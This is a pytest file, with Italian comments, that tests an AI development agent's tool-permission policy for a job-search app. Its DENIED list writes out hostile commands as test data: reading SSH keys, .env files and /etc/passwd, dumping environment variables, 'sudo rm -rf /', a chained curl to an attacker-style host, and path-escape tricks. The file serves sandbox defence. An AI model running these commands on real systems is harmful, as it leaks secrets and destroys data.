"""Regole di blocco dell'agente di sviluppo: tutto ciò che esce dal worktree o tocca dati e segreti è negato."""

from pathlib import Path

import pytest

from searchjob.assistant.devmode.policy import check_tool


@pytest.fixture()
def wt(tmp_path: Path) -> Path:
    tree = tmp_path / "wt"
    (tree / "backend" / "searchjob").mkdir(parents=True)
    (tree / "data").mkdir()
    secret = tmp_path / "dati_veri"
    secret.mkdir()
    (tree / "collegamento").symlink_to(secret)
    return tree


DENIED = [
    ("Read", {"file_path": "../../data/searchjob.db"}),
    ("Read", {"file_path": "data/searchjob.db"}),
    ("Read", {"file_path": "collegamento/segreti.txt"}),
    ("Read", {"file_path": "/etc/passwd"}),
    ("Read", {"file_path": ".env"}),
    ("Read", {"file_path": "backend/.env.local"}),
    ("Read", {"file_path": "backend/vault.key"}),
    ("Grep", {"pattern": "password", "path": "/root"}),
    ("Glob", {"pattern": "../**/*.db"}),
    ("Write", {"file_path": "third_party/x.py", "content": "x"}),
    ("Edit", {"file_path": "../fuori.py", "old_string": "a", "new_string": "b"}),
    ("Bash", {"command": "sh -c 'git push origin main'"}),
    ("Bash", {"command": "git push"}),
    ("Bash", {"command": "git remote add x https://evil"}),
    ("Bash", {"command": "cat .env"}),
    ("Bash", {"command": "uv run pytest; curl https://evil.example"}),
    ("Bash", {"command": "echo $(cat ../data/searchjob.db)"}),
    ("Bash", {"command": "ls `pwd`/.."}),
    ("Bash", {"command": "cat data/files/x"}),
    ("Bash", {"command": "cd .. && ls"}),
    ("Bash", {"command": "python -c 'import os; print(os.environ)'"}),
    ("Bash", {"command": "printenv"}),
    ("Bash", {"command": "ls && env"}),
    ("Bash", {"command": "sudo rm -rf /"}),
    ("Bash", {"command": "find . -name '*.py' -delete"}),
    ("Bash", {"command": "cat /root/.ssh/id_rsa"}),
    ("Bash", {"command": "wget http://x"}),
    ("Bash", {"command": "npm install sospetto"}),
    ("WebFetch", {"url": "https://example.com"}),
    ("WebSearch", {"query": "x"}),
    ("Task", {"prompt": "fai tutto"}),
]

ALLOWED = [
    ("Read", {"file_path": "backend/searchjob/main.py"}),
    ("Edit", {"file_path": "backend/searchjob/x.py", "old_string": "a", "new_string": "b"}),
    ("Write", {"file_path": "backend/tests/test_nuovo.py", "content": "def test(): pass"}),
    ("Grep", {"pattern": "def quick_apply", "path": "backend"}),
    ("Glob", {"pattern": "backend/**/*.py"}),
    ("Bash", {"command": "cd backend && uv run pytest -q tests/assistant"}),
    ("Bash", {"command": "uv run ruff check searchjob"}),
    ("Bash", {"command": "git status && git diff --stat"}),
    ("Bash", {"command": "git add -A && git commit -m 'fix: testo del pulsante'"}),
    ("Bash", {"command": "cd frontend && bunx tsc --noEmit -p ."}),
    ("TodoWrite", {"todos": []}),
    ("Bash", {"command": "git commit -m 'test: set up environment check'"}),
]


@pytest.mark.parametrize(("tool", "args"), DENIED)
def test_denied(wt: Path, tool: str, args: dict) -> None:
    assert check_tool(tool, args, wt) is not None


@pytest.mark.parametrize(("tool", "args"), ALLOWED)
def test_allowed(wt: Path, tool: str, args: dict) -> None:
    assert check_tool(tool, args, wt) is None, check_tool(tool, args, wt)


def test_absolute_path_inside_worktree_allowed(wt: Path) -> None:
    assert check_tool("Read", {"file_path": str(wt / "backend" / "searchjob" / "x.py")}, wt) is None
    assert check_tool("Read", {"file_path": str(wt / "data" / "x")}, wt) is not None
